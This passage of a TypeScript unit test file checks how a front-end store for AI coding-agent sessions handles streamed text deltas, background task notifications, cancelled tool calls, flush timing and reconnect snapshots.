    // must not concatenate across attributions, and the reducer must produce
    // three separate text blocks.
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "main ",
    })
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "sub report",
      parent_tool_use_id: "toolu_parent",
    })
    emitAcpEvent(handlers, {
      seq: 5,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "main tail",
    })
    // Orphan: no such tool call in liveMessage → dropped entirely.
    emitAcpEvent(handlers, {
      seq: 6,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "orphan noise",
      parent_tool_use_id: "toolu_unknown",
    })
    // Parented thinking lands as its own attributed block.
    emitAcpEvent(handlers, {
      seq: 7,
      connection_id: "spawned-conn",
      type: "thinking",
      text: "sub reasoning",
      parent_tool_use_id: "toolu_parent",
    })
    // Non-streaming event flushes the queue deterministically.
    emitAcpEvent(handlers, {
      seq: 8,
      connection_id: "spawned-conn",
      type: "usage_update",
      used: 1,
      size: 100,
    })

    const conn = h.store!.getConnection(TAB)
    const content = conn?.liveMessage?.content ?? []
    const rendered = content.map((b) =>
      b.type === "text" || b.type === "thinking"
        ? { type: b.type, text: b.text, parent: b.parentToolUseId ?? null }
        : { type: b.type }
    )
    expect(rendered).toEqual([
      { type: "tool_call" },
      { type: "text", text: "main ", parent: null },
      { type: "text", text: "sub report", parent: "toolu_parent" },
      { type: "text", text: "main tail", parent: null },
      { type: "thinking", text: "sub reasoning", parent: "toolu_parent" },
    ])
  })

  it("merges consecutive same-parent deltas into one growing block", async () => {
    const handlers = await mountOwnerConnection()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "toolu_parent",
      title: "Agent",
      kind: "other",
      status: "in_progress",
      content: null,
      raw_input: null,
      raw_output: null,
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "part one, ",
      parent_tool_use_id: "toolu_parent",
    })
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "part two",
      parent_tool_use_id: "toolu_parent",
    })
    emitAcpEvent(handlers, {
      seq: 5,
      connection_id: "spawned-conn",
      type: "usage_update",
      used: 1,
      size: 100,
    })
    const content = h.store!.getConnection(TAB)?.liveMessage?.content ?? []
    const texts = content.filter((b) => b.type === "text")
    expect(texts).toHaveLength(1)
    expect(texts[0]).toMatchObject({
      text: "part one, part two",
      parentToolUseId: "toolu_parent",
    })
  })

  it("background_activity mirrors outstanding, applies overlay turns, and notifies settled tasks", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    const { notifyDesktop } = await import("@/lib/desktop-notification")
    const notify = vi.mocked(notifyDesktop)
    notify.mockClear()
    const { getFolderConversation } = await import("@/lib/api")
    vi.mocked(getFolderConversation).mockClear()
    resetConversationRuntimeStore()
    // Bind the agent session id to a runtime conversation so the overlay
    // bridge can resolve it. Model the draft-started shape (the common QA
    // flow): the runtime session key is a virtual NEGATIVE id and the real
    // DB row id (42) is bound separately — the settle refetch must fetch
    // with 42, not the virtual key (which the backend would reject,
    // silently leaving the launch card frozen on its ack).
    const VIRTUAL = -9
    useConversationRuntimeStore
      .getState()
      .actions.setExternalId(VIRTUAL, "sess-1")
    useConversationRuntimeStore
      .getState()
      .actions.setDbConversationId(VIRTUAL, 42)

    const handlers = await mountOwnerConnection()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "background_activity",
      session_id: "sess-1",
      turns: [
        {
          id: "bg-100-0",
          role: "assistant",
          blocks: [{ type: "text", text: "build finished cleanly" }],
          timestamp: "2026-07-07T03:47:08.000Z",
        },
      ],
      outstanding: 2,
      outstanding_tasks: [
        {
          task_id: "agent2",
          kind: "agent",
          tool_use_id: "toolu_02",
          description: "Survey the runners",
          started_at_ms: 1_000,
        },
        { task_id: "shell1", kind: "shell", started_at_ms: 2_000 },
      ],
      settled: [
        {
          task_id: "agent1",
          status: "completed",
          summary: 'Agent "Run pnpm build" finished',
          tool_use_id: "toolu_01",
          result: "Build succeeded (exit code 0).",
        },
      ],
      watermark: 4096,
    })

    // 1. outstanding mirrored onto the connection: the count for the teardown
    //    gates, the tasks one by one for the composer's running list.
    expect(h.store!.getConnection(TAB)?.backgroundOutstanding).toBe(2)
    expect(
      h.store!.getConnection(TAB)?.backgroundTasks.map((t) => t.task_id)
    ).toEqual(["agent2", "shell1"])

    // 2. overlay turn upserted into the runtime session — under the RUNTIME
    //    key (that's the session the panel renders).
    const session = useConversationRuntimeStore
      .getState()
      .byConversationId.get(VIRTUAL)
    expect(session?.backgroundTurns).toHaveLength(1)
    expect(session?.backgroundTurns[0]).toMatchObject({
      watermark: 4096,
      turn: { id: "bg-100-0" },
    })

    // 3. ONE OS notification for the batch. A single settled task still
    //    carries its summary; the redacted variant never does.
    expect(notify).toHaveBeenCalledTimes(1)
    expect(notify.mock.calls[0][0]).toBe("background_task")
    expect(notify.mock.calls[0][1].body).toContain(
      'Agent "Run pnpm build" finished'
    )
    expect(notify.mock.calls[0][1].redactedBody).not.toContain(
      'Agent "Run pnpm build" finished'
    )

    // 4. the settlement flips the launch card IN-MEMORY (no detail refetch):
    //    with no promoted card yet (it's mid-stream), it's queued under the
    //    runtime key by `tool_use_id` for COMPLETE_TURN to apply.
    expect(vi.mocked(getFolderConversation)).not.toHaveBeenCalled()
    expect(session?.pendingBackgroundSettlements).toEqual([
      {
        toolUseId: "toolu_01",
        taskId: "agent1",
        status: "completed",
        summary: 'Agent "Run pnpm build" finished',
        result: "Build succeeded (exit code 0).",
        interim: false,
      },
    ])

    // Accounting-only follow-up (work settles to zero): mirror updates, no
    // duplicate overlay entries, no extra notification.
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "background_activity",
      session_id: "sess-1",
      outstanding: 0,
      watermark: 4200,
    })
    expect(h.store!.getConnection(TAB)?.backgroundOutstanding).toBe(0)
    // Each event is the whole set: one that omits it lists nothing.
    expect(h.store!.getConnection(TAB)?.backgroundTasks).toEqual([])
    expect(
      useConversationRuntimeStore.getState().byConversationId.get(VIRTUAL)
        ?.backgroundTurns
    ).toHaveLength(1)
    expect(notify).toHaveBeenCalledTimes(1)

    resetConversationRuntimeStore()
  })

  // Claude Code notifies `completed` for a sub-agent that ended its run while
  // background work of its own still runs, and says it will notify again: no
  // task ended, so nothing is announced, but its card still flips to the
  // interim result.
  it("background_activity announces no interim notification", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    const { notifyDesktop } = await import("@/lib/desktop-notification")
    const notify = vi.mocked(notifyDesktop)
    notify.mockClear()
    h.requestWindowAttention.mockClear()
    resetConversationRuntimeStore()
    useConversationRuntimeStore.getState().actions.setExternalId(-9, "sess-1")

    const handlers = await mountOwnerConnection()
    const interim = {
      task_id: "agent1",
      status: "completed",
      summary: 'Agent "probe" is waiting on its own background work',
      tool_use_id: "toolu_01",
      result: "interim",
      interim: true,
    }
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "background_activity",
      session_id: "sess-1",
      outstanding: 1,
      settled: [interim],
      watermark: 100,
    })
    expect(notify).not.toHaveBeenCalled()
    expect(h.requestWindowAttention).not.toHaveBeenCalled()
    expect(
      useConversationRuntimeStore.getState().byConversationId.get(-9)
        ?.pendingBackgroundSettlements
    ).toEqual([
      {
        toolUseId: "toolu_01",
        taskId: "agent1",
        status: "completed",
        summary: 'Agent "probe" is waiting on its own background work',
        result: "interim",
        interim: true,
      },
    ])

    // In a batch with a task that did finish, only that one is announced.
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "background_activity",
      session_id: "sess-1",
      outstanding: 1,
      settled: [
        { ...interim, task_id: "agent2", tool_use_id: "toolu_02" },
        {
          task_id: "agent3",
          status: "completed",
          summary: 'Agent "build" finished',
          tool_use_id: "toolu_03",
          result: "ok",
        },
      ],
      watermark: 200,
    })
    expect(notify).toHaveBeenCalledTimes(1)
    expect(notify.mock.calls[0][1].body).toContain('Agent "build" finished')

    resetConversationRuntimeStore()
  })

  // codeg ends a turn the moment the user stops it, so the reports closing its
  // open calls arrive out of turn — after the panel promoted it. They settle
  // that turn's cards, for a turn the user stopped and until the next prompt.
  it("settles a stopped turn's promoted cards with the reports that close them", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    const originalRaf = globalThis.requestAnimationFrame
    const originalCancelRaf = globalThis.cancelAnimationFrame
    // Tool-call updates flush on the next frame; run frames by hand.
    const frames: FrameRequestCallback[] = []
    vi.stubGlobal("requestAnimationFrame", (cb: FrameRequestCallback) => {
      frames.push(cb)
      return frames.length
    })
    vi.stubGlobal("cancelAnimationFrame", () => {})
    const runFrames = () =>
      act(() => {
        while (frames.length > 0) frames.shift()!(0)
      })
    try {
      resetConversationRuntimeStore()
      const runtime = useConversationRuntimeStore.getState().actions
      runtime.setExternalId(-9, "sess-1")
      const handlers = await mountOwnerConnection()
      let seq = 0
      const runTurn = (id: string, stopReason: string, settledId?: string) => {
        emitAcpEvent(handlers, {
          seq: ++seq,
          connection_id: "spawned-conn",
          type: "status_changed",
          status: "prompting",
        })
        if (settledId) {
          emitAcpEvent(handlers, {
            seq: ++seq,
            connection_id: "spawned-conn",
            type: "tool_call",
            tool_call_id: settledId,
            title: "Read",
            kind: "read",
            status: "completed",
            content: "file body",
            raw_input: JSON.stringify({ file_path: "/tmp/x/a.txt" }),
            raw_output: null,
          })
        }
        emitAcpEvent(handlers, {
          seq: ++seq,
          connection_id: "spawned-conn",
          type: "tool_call",
          tool_call_id: id,
          title: "sleep 30",
          kind: "execute",
          status: "pending",
          content: null,
          raw_input: JSON.stringify({ command: "sleep 30" }),
          raw_output: null,
        })
        emitAcpEvent(handlers, {
          seq: ++seq,
          connection_id: "spawned-conn",
          type: "turn_complete",
          session_id: "sess-1",
          stop_reason: stopReason,
        })
        // The panel's promotion on the prompting→idle edge.
        runtime.setLiveMessage(
          -9,
          h.store!.getConnection(TAB)!.liveMessage,
          true
        )
        runtime.completeTurn(-9)
      }
      const closeCall = (id: string) => {
        emitAcpEvent(handlers, {
          seq: ++seq,
          connection_id: "spawned-conn",
          type: "tool_call_update",
          tool_call_id: id,
          title: null,
          status: "failed",
          content: "The user doesn't want to proceed with this tool use.",
          raw_input: null,
          raw_output: null,
        })
        runFrames()
      }
      const blocksOf = (id: string) =>
        (
          useConversationRuntimeStore.getState().byConversationId.get(-9)
            ?.localTurns ?? []
        )
          .flatMap((turn) => turn.blocks)
          .filter(
            (b) =>
              (b.type === "tool_use" || b.type === "tool_result") &&
              b.tool_use_id === id
          )

      emitAcpEvent(handlers, {
        seq: ++seq,
        connection_id: "spawned-conn",
        type: "session_started",
        session_id: "sess-1",
      })
      runTurn("toolu_1", "cancelled")
      expect(blocksOf("toolu_1")).toMatchObject([
        { type: "tool_use", status: "pending" },
      ])
      closeCall("toolu_1")
      expect(blocksOf("toolu_1")).toMatchObject([
        { type: "tool_use", status: "failed" },
        {
          type: "tool_result",
          output_preview:
            "The user doesn't want to proceed with this tool use.",
          is_error: true,
        },
      ])

      // A progress report folds in and rides along to the one that closes the
      // call, which lands as it would have inside the turn: streamed output
      // wins over the closing's text.
      runTurn("toolu_2", "cancelled")
      emitAcpEvent(handlers, {
        seq: ++seq,
        connection_id: "spawned-conn",
        type: "tool_call_update",
        tool_call_id: "toolu_2",
        title: null,
        status: "in_progress",
        content: null,
        raw_input: null,
        raw_output: "partial\n",
        raw_output_append: true,
      })
      runFrames()
      expect(blocksOf("toolu_2")).toMatchObject([
        { type: "tool_use", status: "pending" },
      ])
      closeCall("toolu_2")
      expect(blocksOf("toolu_2")).toMatchObject([
        { type: "tool_use", status: "failed" },
        { type: "tool_result", output_preview: "partial\n", is_error: true },
      ])

      // A turn that ended on its own leaves a late report out of its cards.
      runTurn("toolu_3", "end_turn")
      closeCall("toolu_3")
      expect(blocksOf("toolu_3")).toMatchObject([
        { type: "tool_use", status: "pending" },
      ])

      // The next prompt closes a stopped turn's window, announced by its
      // status event or by a snapshot that already carries it.
      const cancelledTurn = () => h.store!.getConnection(TAB)!.cancelledTurn
      runTurn("toolu_4", "cancelled")
      expect(cancelledTurn()?.openCalls).toEqual(new Set(["toolu_4"]))
      emitAcpEvent(handlers, {
        seq: ++seq,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      })
      expect(cancelledTurn()).toBeNull()

      // Only the calls the turn left open are its reports' to settle.
      runTurn("toolu_5", "cancelled", "toolu_read")
      expect(cancelledTurn()?.openCalls).toEqual(new Set(["toolu_5"]))
      const hydrate = (status: string) => {
        h.denormalizeSnapshot.mockReturnValue({
          ...snapshotBase(),
          status,
          sessionId: "sess-1",
          eventSeq: ++seq,
        })
        hydrateSnapshot(handlers, {
          event_seq: seq,
        } as unknown as LiveSessionSnapshot)
      }
      hydrate("connected")
      expect(cancelledTurn()).not.toBeNull()
      hydrate("prompting")
      expect(cancelledTurn()).toBeNull()
    } finally {
      vi.stubGlobal("requestAnimationFrame", originalRaf)
      vi.stubGlobal("cancelAnimationFrame", originalCancelRaf)
      resetConversationRuntimeStore()
    }
  })

  // A hidden page (minimised or tray-hidden window, background tab) runs no
  // frames, so a stopped turn's closing report can still be waiting for one
  // when a queued follow-up starts the next turn. It is the stopped turn's.
  it("settles a stopped turn's card with a report no frame flushed before the next prompt", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    const originalRaf = globalThis.requestAnimationFrame
    const originalCancelRaf = globalThis.cancelAnimationFrame
    // No frame ever runs: the page is hidden.
    vi.stubGlobal("requestAnimationFrame", () => 1)
    vi.stubGlobal("cancelAnimationFrame", () => {})
    try {
      resetConversationRuntimeStore()
      const runtime = useConversationRuntimeStore.getState().actions
      runtime.setExternalId(-9, "sess-1")
      const handlers = await mountOwnerConnection()
      let seq = 0
      const prompting = () =>
        emitAcpEvent(handlers, {
          seq: ++seq,
          connection_id: "spawned-conn",
          type: "status_changed",
          status: "prompting",
        })
      emitAcpEvent(handlers, {
        seq: ++seq,
        connection_id: "spawned-conn",
        type: "session_started",
        session_id: "sess-1",
      })
      prompting()
      emitAcpEvent(handlers, {
        seq: ++seq,
        connection_id: "spawned-conn",
        type: "tool_call",
        tool_call_id: "toolu_hidden",
        title: "sleep 30",
        kind: "execute",
        status: "pending",
        content: null,
        raw_input: JSON.stringify({ command: "sleep 30" }),
        raw_output: null,
      })
      emitAcpEvent(handlers, {
        seq: ++seq,
        connection_id: "spawned-conn",
        type: "turn_complete",
        session_id: "sess-1",
        stop_reason: "cancelled",
      })
      runtime.setLiveMessage(-9, h.store!.getConnection(TAB)!.liveMessage, true)
      runtime.completeTurn(-9)
      emitAcpEvent(handlers, {
        seq: ++seq,
        connection_id: "spawned-conn",
        type: "tool_call_update",
        tool_call_id: "toolu_hidden",
        title: null,
        status: "failed",
        content: "The user doesn't want to proceed with this tool use.",
        raw_input: null,
        raw_output: null,
      })
      prompting()

      const promoted = (
        useConversationRuntimeStore.getState().byConversationId.get(-9)
          ?.localTurns ?? []
      )
        .flatMap((turn) => turn.blocks)
        .filter(
          (b) =>
            (b.type === "tool_use" || b.type === "tool_result") &&
            b.tool_use_id === "toolu_hidden"
        )
      expect(promoted).toMatchObject([
        { type: "tool_use", status: "failed" },
        { type: "tool_result", is_error: true },
      ])
      expect(h.store!.getConnection(TAB)!.liveMessage?.content).toEqual([])
    } finally {
      vi.stubGlobal("requestAnimationFrame", originalRaf)
      vi.stubGlobal("cancelAnimationFrame", originalCancelRaf)
      resetConversationRuntimeStore()
    }
  })

  it("lands tool-call updates on a hidden page that runs no frames", async () => {
    const originalRaf = globalThis.requestAnimationFrame
    const originalCancelRaf = globalThis.cancelAnimationFrame
    vi.stubGlobal("requestAnimationFrame", () => 1)
    vi.stubGlobal("cancelAnimationFrame", () => {})
    try {
      const handlers = await mountOwnerConnection()
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      })
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "tool_call",
        tool_call_id: "toolu_bg",
        title: "build",
        kind: "execute",
        status: "pending",
        content: null,
        raw_input: JSON.stringify({ command: "build" }),
        raw_output: null,
      })
      emitAcpEvent(handlers, {
        seq: 3,
        connection_id: "spawned-conn",
        type: "tool_call_update",
        tool_call_id: "toolu_bg",
        title: null,
        status: "in_progress",
        content: null,
        raw_input: null,
        raw_output: "compiling\n",
      })
      const statusOf = () => {
        const block = h
          .store!.getConnection(TAB)!
          .liveMessage?.content.find(
            (b) => b.type === "tool_call" && b.info.tool_call_id === "toolu_bg"
          )
        return block?.type === "tool_call" ? block.info.status : null
      }
      expect(statusOf()).toBe("pending")
      await act(async () => {
        await new Promise((resolve) => setTimeout(resolve, 400))
      })
      expect(statusOf()).toBe("in_progress")
    } finally {
      vi.stubGlobal("requestAnimationFrame", originalRaf)
      vi.stubGlobal("cancelAnimationFrame", originalCancelRaf)
    }
  })
})

describe("streaming flush window widens with the run it re-renders", () => {
  async function mountStreamingOwner() {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    return handlers
  }

  function liveTextFor(key: string): string {
    const content = h.store!.getConnection(key)?.liveMessage?.content ?? []
    return content
      .map((block) => (block.type === "text" ? block.text : ""))
      .join("")
  }

  function liveText(): string {
    return liveTextFor(TAB)
  }

  /** A second conversation streaming at the same time, on its own connection. */
  const OTHER_TAB = "conv-2-claude_code-43"

  async function mountTwoStreamingOwners() {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    h.acpConnect.mockReset()
    h.acpConnect
      .mockResolvedValueOnce("conn-a")
      .mockResolvedValueOnce("conn-b")
      .mockResolvedValue("conn-extra")
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/a", "sess-a", 42)
    })
    const a = latestAttachHandlers()
    await act(async () => {
      await h.actions!.connect(OTHER_TAB, "claude_code", "/tmp/b", "sess-b", 43)
    })
    const b = latestAttachHandlers()
    for (const [handlers, id] of [
      [a, "conn-a"],
      [b, "conn-b"],
    ] as const) {
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: id,
        type: "status_changed",
        status: "prompting",
      })
    }
    return { a, b }
  }

  it("holds a long run for more frames, and delivers exactly what arrived", async () => {
    const handlers = await mountStreamingOwner()
    // Mount and connect on real timers (they await the transport); only the
    // flush window below is driven by hand.
    vi.useFakeTimers()
    try {
      // First delta of the turn: the live message is empty, so the window is
      // the single frame it has always been.
      const head = "a".repeat(9000)
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "content_delta",
        text: head,
      })
      expect(liveText()).toBe("")
      act(() => {
        vi.advanceTimersByTime(STREAM_FLUSH_FRAME_MS)
      })
      expect(liveText()).toBe(head)

      // The next delta is armed against a 9000-character run, which is past
      // the first step: one frame is no longer enough to release it.
      emitAcpEvent(handlers, {
        seq: 3,
        connection_id: "spawned-conn",
        type: "content_delta",
        text: "b",
      })
      act(() => {
        vi.advanceTimersByTime(STREAM_FLUSH_FRAME_MS)
      })
      expect(liveText()).toBe(head)
      act(() => {
        vi.advanceTimersByTime(STREAM_FLUSH_FRAME_MS)
      })
      expect(liveText()).toBe(`${head}b`)

      // Whatever the window, every chunk lands once and in order.
      let expected = `${head}b`
      for (let i = 0; i < 40; i++) {
        const text = `-${i}-`
        expected += text
        emitAcpEvent(handlers, {
          seq: 4 + i,
          connection_id: "spawned-conn",
          type: "content_delta",
          text,
        })
        act(() => {
          vi.advanceTimersByTime(STREAM_FLUSH_MAX_MS)
        })
      }
      expect(liveText()).toBe(expected)
    } finally {
      vi.useRealTimers()
    }
  })

  // The window is sized by the RUN the batch appends to, not by how much the
  // turn has said in total: a reply that has already written 9 KB and then ran
  // a tool is back to rendering a short block, and must not keep paying for
  // the prose above it.
  it("returns to a single frame when a new run starts", async () => {
    const handlers = await mountStreamingOwner()
    vi.useFakeTimers()
    try {
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "content_delta",
        text: "a".repeat(9000),
      })
      act(() => {
        vi.advanceTimersByTime(STREAM_FLUSH_FRAME_MS)
      })

      // A tool call closes the prose run (and flushes the queue itself), so
      // the reply that resumes after it starts short again.
      emitAcpEvent(handlers, {
        seq: 3,
        connection_id: "spawned-conn",
        type: "tool_call",
        tool_call_id: "toolu_1",
        title: "Read",
        kind: "read",
        status: "in_progress",
        content: null,
        raw_input: null,
        raw_output: null,
      })
      emitAcpEvent(handlers, {
        seq: 4,
        connection_id: "spawned-conn",
        type: "content_delta",
        text: "after",
      })
      act(() => {
        vi.advanceTimersByTime(STREAM_FLUSH_FRAME_MS)
      })
      expect(liveText()).toBe(`${"a".repeat(9000)}after`)

      // And it stays there while the new run is short, even though the turn
      // now holds more than 9 KB in total.
      emitAcpEvent(handlers, {
        seq: 5,
        connection_id: "spawned-conn",
        type: "content_delta",
        text: " more",
      })
      act(() => {
        vi.advanceTimersByTime(STREAM_FLUSH_FRAME_MS)
      })
      expect(liveText()).toBe(`${"a".repeat(9000)}after more`)
    } finally {
      vi.useRealTimers()
    }
  })

  // An event that flushes the queue mid-window must CANCEL that window, not
  // just forget it. A forgotten timer still fires, releases whatever the next
  // window had queued, and takes the ref down with it — so the window after it
  // is forgotten too. One such event per turn is enough to halve the cadence,
  // and a long turn has many (`usage_update`, `tool_call_update`, …), so the
  // widening decays back to a flat 16 ms over exactly the turns it is for.
  it("cancels the pending window when an event flushes the queue early", async () => {
    const handlers = await mountStreamingOwner()
    vi.useFakeTimers()
    try {
      const head = "a".repeat(9000)
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "content_delta",
        text: head,
      })
      act(() => {
        vi.advanceTimersByTime(STREAM_FLUSH_FRAME_MS)
      })
      expect(liveText()).toBe(head)

      // Arms a two-frame window against the 9 KB run.
      emitAcpEvent(handlers, {
        seq: 3,
        connection_id: "spawned-conn",
        type: "content_delta",
        text: "b",
      })
      act(() => {
        vi.advanceTimersByTime(STREAM_FLUSH_FRAME_MS)
      })
      expect(liveText()).toBe(head)

      // One frame in, a non-streaming event flushes the queue itself.
      emitAcpEvent(handlers, {
        seq: 4,
        connection_id: "spawned-conn",
        type: "usage_update",
        used: 1_000,
        size: 200_000,
      })
      expect(liveText()).toBe(`${head}b`)

      // The next delta arms its own two-frame window from here. The window the
      // flush pre-empted must not fire inside it and cut it short.
      emitAcpEvent(handlers, {
        seq: 5,
        connection_id: "spawned-conn",
        type: "content_delta",
        text: "c",
      })
      act(() => {
        vi.advanceTimersByTime(STREAM_FLUSH_FRAME_MS)
      })
      expect(liveText()).toBe(`${head}b`)
      act(() => {
        vi.advanceTimersByTime(STREAM_FLUSH_FRAME_MS)
      })
      expect(liveText()).toBe(`${head}bc`)
    } finally {
      vi.useRealTimers()
    }
  })

  // Codeg runs several agents at once by design. A window sized from what one
  // conversation is re-rendering must not be charged to another — least of all
  // to a background one that costs nothing to flush and gains nothing by
  // waiting.
  it("never makes one conversation wait on another's long reply", async () => {
    const { a, b } = await mountTwoStreamingOwners()
    vi.useFakeTimers()
    try {
      const head = "a".repeat(9000)
      emitAcpEvent(a, {
        seq: 2,
        connection_id: "conn-a",
        type: "content_delta",
        text: head,
      })
      act(() => {
        vi.advanceTimersByTime(STREAM_FLUSH_FRAME_MS)
      })
      expect(liveTextFor(TAB)).toBe(head)

      // A's next delta is armed against its 9 KB run — two frames. B has said
      // nothing, so B's is one, and B must get it.
      emitAcpEvent(a, {
        seq: 3,
        connection_id: "conn-a",
        type: "content_delta",
        text: "A",
      })
      emitAcpEvent(b, {
        seq: 2,
        connection_id: "conn-b",
        type: "content_delta",
        text: "B",
      })
      act(() => {
        vi.advanceTimersByTime(STREAM_FLUSH_FRAME_MS)
      })
      expect(liveTextFor(OTHER_TAB)).toBe("B")
      expect(liveTextFor(TAB)).toBe(head)

      act(() => {
        vi.advanceTimersByTime(STREAM_FLUSH_FRAME_MS)
      })
      expect(liveTextFor(TAB)).toBe(`${head}A`)
    } finally {
      vi.useRealTimers()
    }
  })

  // The other half of the same rule: flushing one conversation out of turn
  // must not release another's window early either.
  it("does not let one conversation's event flush another's queue", async () => {
    const { a, b } = await mountTwoStreamingOwners()
    vi.useFakeTimers()
    try {
      emitAcpEvent(a, {
        seq: 2,
        connection_id: "conn-a",
        type: "content_delta",
        text: "A",
      })
      emitAcpEvent(b, {
        seq: 2,
        connection_id: "conn-b",
        type: "content_delta",
        text: "B",
      })
      // B's tool call flushes B's queue, and only B's.
      emitAcpEvent(b, {
        seq: 3,
        connection_id: "conn-b",
        type: "tool_call",
        tool_call_id: "toolu_1",
        title: "Read",
        kind: "read",
        status: "in_progress",
        content: null,
        raw_input: null,
        raw_output: null,
      })
      // Positive half: the out-of-turn flush really did fire, so A's empty
      // reading below is scoping, not a flush that silently does nothing.
      expect(liveTextFor(OTHER_TAB)).toBe("B")
      expect(liveTextFor(TAB)).toBe("")

      act(() => {
        vi.advanceTimersByTime(STREAM_FLUSH_FRAME_MS)
      })
      expect(liveTextFor(TAB)).toBe("A")
    } finally {
      vi.useRealTimers()
    }
  })

  // A snapshot REPLACES the live message wholesale. Deltas still coalescing
  // when one lands would append to the message it installed — which already
  // contains them, because the snapshot is generated at a higher seq — and
  // the reply shows the same prose twice. The attach stream re-emits a
  // snapshot on RECONNECT, mid-turn, so this is what a dropped WebSocket does
  // to a streaming reply, not a corner case.
  it("lands coalesced deltas before a mid-turn snapshot replaces the message", async () => {
    const handlers = await mountStreamingOwner()
    vi.useFakeTimers()
    try {
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "content_delta",
        text: "hello ",
      })
      expect(liveText()).toBe("")

      // The reconnect snapshot was generated after that delta reached the
      // backend, so it already carries the text sitting in our window. Still
      // `prompting`: the turn did not stop because the socket did.
      h.denormalizeSnapshot.mockReturnValue({
        connectionId: "spawned-conn",
        status: "prompting",
        sessionId: null,
        modes: null,
        configOptions: null,
        availableCommands: null,
        usage: null,
        liveMessage: {
          id: "live-1",
          role: "assistant",
          content: [{ type: "text", text: "hello " }],
          startedAt: 0,
        },
        pendingPermission: null,
        pendingAskQuestion: null,
        pendingUserMessage: null,
        promptCapabilities: null,
        selectorsReady: false,
        supportsFork: false,
        configStale: false,
        configStaleKind: null,
        lastError: null,
        eventSeq: 9,
        activeDelegations: [],
        delegatedChildren: [],
      })
      hydrateSnapshot(handlers, {
        event_seq: 9,
      } as unknown as LiveSessionSnapshot)

      act(() => {
        vi.advanceTimersByTime(STREAM_FLUSH_MAX_MS)
      })
      expect(liveText()).toBe("hello ")
    } finally {
      vi.useRealTimers()
    }
  })

  // …and FLUSH is why that is a flush and not a discard. A snapshot behind
  // our cursor takes the stale branch, which merges selector fields and
  // leaves `liveMessage` alone — so it never redelivers the queued prose, and
  // dropping the queue there would lose it outright. Which branch a snapshot
  // takes isn't knowable at the call site, so the safe move is the one that
  // is correct on both.
  it("keeps coalesced deltas a stale snapshot will not redeliver", async () => {
    const handlers = await mountStreamingOwner()
    vi.useFakeTimers()
    try {
      emitAcpEvent(handlers, {
        seq: 4,
        connection_id: "spawned-conn",
        type: "content_delta",
        text: "hello ",
      })
      expect(liveText()).toBe("")

      // eventSeq 2 is behind the cursor the delta above advanced to 4, so
      // this hydrate takes the stale branch. Note it carries no live message
      // of its own — the stale branch would ignore one anyway.
      h.denormalizeSnapshot.mockReturnValue({
        connectionId: "spawned-conn",
        status: "connected",
        sessionId: null,
        modes: null,
        configOptions: null,
        availableCommands: null,
        usage: null,
        liveMessage: null,
        pendingPermission: null,
        pendingAskQuestion: null,
        pendingUserMessage: null,
        promptCapabilities: null,
        selectorsReady: true,
        supportsFork: false,
        configStale: false,
        configStaleKind: null,
        lastError: null,
        eventSeq: 2,
        activeDelegations: [],
        delegatedChildren: [],
      })
      hydrateSnapshot(handlers, {
        event_seq: 2,
      } as unknown as LiveSessionSnapshot)

      // The stale branch merged its latched field and left the turn alone…
      expect(h.store!.getConnection(TAB)?.selectorsReady).toBe(true)
      expect(h.store!.getConnection(TAB)?.status).toBe("prompting")
      // …and the prose that was mid-window is on screen, not dropped.
      expect(liveText()).toBe("hello ")

      act(() => {
        vi.advanceTimersByTime(STREAM_FLUSH_MAX_MS)
      })
      expect(liveText()).toBe("hello ")
    } finally {
      vi.useRealTimers()
    }
  })

  // Removing the entry disarms its window: "no connection, no queue".
  //
  // Asserted on the timer rather than on rendered text, because the text is
  // already defended twice over — `status_changed` flushes before it applies
  // `prompting`, and the out-of-turn guard drops a batch for a connection
  // that isn't prompting — so a leak would have to thread between both to
  // show up on screen. The invariant is the thing worth pinning: context keys
  // are REUSED (close a tab mid-turn and reopen it and the next connection is
  // handed the same `conv-<id>-<agent>-<folder>` string), and a window that
  // outlives its connection is a dispatch aimed at whoever holds the key up
  // to STREAM_FLUSH_MAX_MS later. Cheap to keep impossible; unpleasant to
  // rediscover from a duplicated paragraph in someone's reply.
